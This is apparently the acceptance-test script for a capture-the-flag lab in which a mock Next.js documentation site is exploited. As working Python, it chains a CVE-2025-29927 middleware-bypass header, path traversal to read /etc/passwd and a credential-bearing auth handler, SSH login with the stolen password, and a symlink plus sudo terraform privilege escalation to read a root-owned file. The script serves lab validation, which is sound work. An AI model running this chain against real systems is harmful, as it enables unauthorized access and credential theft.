import os
import sys

import paramiko
import requests
from urllib.parse import urlparse

BASE = os.environ.get("TARGET_URL", "http://previous.test").rstrip("/")
EXPECTED = {
    "web": os.environ["EXPECTED_WEB_FLAG"],
    "file": os.environ["EXPECTED_FILE_FLAG"],
    "user": os.environ["EXPECTED_USER_FLAG"],
    "root": os.environ["EXPECTED_ROOT_FLAG"],
}
TARGET_HOST = os.environ.get("TARGET_HOST", urlparse(BASE).hostname or "previous.test")
PASSWORD = "MyNameIsJeremyAndILovePancakes"
PREVIOUS_MODE = os.environ.get("PREVIOUS_MODE", "root")
if PREVIOUS_MODE not in {"web", "file", "user", "root", "integrated"}:
    raise SystemExit("PREVIOUS_MODE must be web, file, user, root or integrated")
BYPASS = {
    "x-middleware-subrequest":
        "middleware:middleware:middleware:middleware:middleware"
}


def require(condition, message):
    if not condition:
        raise RuntimeError(message)
    print("PASS: " + message)


def ssh_command(client, command, input_text=None, pty=False):
    stdin, stdout, stderr = client.exec_command(command, get_pty=pty, timeout=25)
    if input_text is not None:
        stdin.write(input_text)
        stdin.flush()
    output = stdout.read().decode(errors="replace")
    error = stderr.read().decode(errors="replace")
    status = stdout.channel.recv_exit_status()
    return status, output, error


def main():
    require(
        TARGET_HOST == (urlparse(BASE).hostname or ""),
        "HTTP and SSH player paths both use the target IP/host discovered by the runner"
    )
    home = requests.get(BASE + "/", timeout=10)
    require(
        home.status_code == 200 and "PreviousJS" in home.text
        and 'href="/docs"' in home.text and 'href="/signin"' in home.text
        and "Documentation · Community · Status" not in home.text,
        "public PreviousJS landing page links to real Docs and Sign-in routes"
    )

    denied = requests.get(BASE + "/docs", allow_redirects=False, timeout=10)
    require(denied.status_code in (302, 307) and "/signin" in denied.headers.get("Location", ""),
            "unauthenticated Docs access is redirected to sign-in")

    download_denied = requests.get(
        BASE + "/api/download", params={"example": "hello-world.ts"},
        allow_redirects=False, timeout=10
    )
    require(download_denied.status_code in (302, 307),
            "unauthenticated example download is protected")

    login = requests.Session()
    csrf_response = login.get(BASE + "/api/auth/csrf", timeout=10)
    require(csrf_response.status_code == 200, "NextAuth CSRF endpoint is available")
    csrf = csrf_response.json()["csrfToken"]
    login_response = login.post(
        BASE + "/api/auth/callback/credentials",
        data={
            "csrfToken": csrf,
            "username": "jeremy",
            "password": PASSWORD,
            "callbackUrl": BASE + "/docs",
            "json": "true",
        },
        headers={"X-Auth-Return-Redirect": "1"},
        allow_redirects=False,
        timeout=10,
    )
    require(login_response.status_code == 200 and
            any("session-token" in name for name in login.cookies.keys()),
            "real NextAuth Credentials login issues a session")
    docs_routes = {
        "/docs": "Build with confidence.",
        "/docs/content/getting-started": "Getting started",
        "/docs/content/examples": "Examples",
        "/docs/components/layout": "Layout component",
        "/docs/components/sidebar": "Sidebar component",
    }
    for route, expected_title in docs_routes.items():
        page = login.get(BASE + route, timeout=10)
        require(page.status_code == 200 and expected_title in page.text,
                "authenticated Docs route " + route + " renders")


    bypassed_docs = requests.get(
        BASE + "/docs/content/examples", headers=BYPASS, timeout=10
    )
    require(
        bypassed_docs.status_code == 200 and EXPECTED["web"] in bypassed_docs.text
        and "Current release fingerprint" in bypassed_docs.text
        and "verification token" not in bypassed_docs.text,
        "CVE-2025-29927 bypass reaches the protected Examples page and its release fingerprint"
    )
    if PREVIOUS_MODE == "web":
        print("ACCEPTANCE PASS: Previous Docs Challenge stopped after the exact Web Flag")
        return

    normal_example = requests.get(
        BASE + "/api/download", params={"example": "hello-world.ts"},
        headers=BYPASS, timeout=10
    )
    require(
        normal_example.status_code == 200
        and b'import { App } from "previous";' in normal_example.content
        and b"const app = new App();" in normal_example.content
        and b"app.start()" in normal_example.content,
        "normal example download returns coherent starter source"
    )

    passwd = requests.get(
        BASE + "/api/download", params={"example": "../../../../../../etc/passwd"},
        headers=BYPASS, timeout=10
    )
    require(passwd.status_code == 200 and "www-data" in passwd.text,
            "download endpoint exposes a real system file through traversal")

    file_flag = requests.get(
        BASE + "/api/download",
        params={"example": "../../.next/server/pages/api/auth/flag2.txt"},
        headers=BYPASS,
        timeout=10,
    )
    require(file_flag.status_code == 200 and file_flag.text.strip() == EXPECTED["file"],
            "download traversal reads the adjacent flag2.txt and returns Flag 2")
    if PREVIOUS_MODE == "file":
        print("ACCEPTANCE PASS: Previous Download Challenge stopped after the exact File Flag")
        return

    handler = requests.get(
        BASE + "/api/download",
        params={"example": "../../.next/server/pages/api/auth/[...nextauth].js"},
        headers=BYPASS,
        timeout=10,
    )
    require(handler.status_code == 200 and PASSWORD in handler.text,
            "download traversal reads the compiled NextAuth handler and credential")

    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        hostname=TARGET_HOST,
        port=22,
        username="jeremy",
        password=PASSWORD,
        look_for_keys=False,
        allow_agent=False,
        timeout=12,
        banner_timeout=12,
        auth_timeout=12,
    )
    status, user_output, _ = ssh_command(client, "cat /home/jeremy/user.txt")
    require(status == 0 and user_output.strip() == EXPECTED["user"],
            "recovered application credential authenticates over OpenSSH and retrieves User Flag")
    if PREVIOUS_MODE == "user":
        client.close()
        print("ACCEPTANCE PASS: Previous SSH Challenge stopped after the exact User Flag")
        return

    denied_root, denied_output, denied_error = ssh_command(client, "cat /root/root.txt")
    require(denied_root != 0 and "Permission denied" in (denied_output + denied_error),
            "ordinary jeremy account cannot directly read the Root Flag")

    setup_command = (
        "mkdir -p /dev/shm/root/examples && "
        "ln -sfn /root/root.txt /dev/shm/root/examples/hello-world.ts"
    )
    setup_status, _, _ = ssh_command(client, setup_command)
    require(setup_status == 0, "jeremy can create a symlink satisfying the Terraform path validation")

    terraform_status, terraform_output, terraform_error = ssh_command(
        client,
        "sudo -k; TF_VAR_source_path=/dev/shm/root/examples/hello-world.ts "
        "sudo -S -p '' /usr/bin/terraform -chdir=/opt/examples apply",
        input_text=PASSWORD + "\nyes\n",
        pty=True,
    )
    require(terraform_status == 0 and "Apply complete" in terraform_output + terraform_error,
            "sudo Terraform applies the real Provider with the symlinked source path")

    root_response = requests.get(BASE + "/examples/hello-world.ts", timeout=10)
    require(root_response.status_code == 200 and root_response.text.strip() == EXPECTED["root"],
            "real Terraform Provider copies the protected Root Flag into the public examples path")
    client.close()
    print("PASS: Previous four-stage real player path and all four immutable Flags verified")
    print("ACCEPTANCE PASS: Previous " + PREVIOUS_MODE + " Challenge completed from a clean target")


if __name__ == "__main__":
    try:
        main()
    except Exception as exc:
        print("FAIL: " + str(exc), file=sys.stderr)
        raise
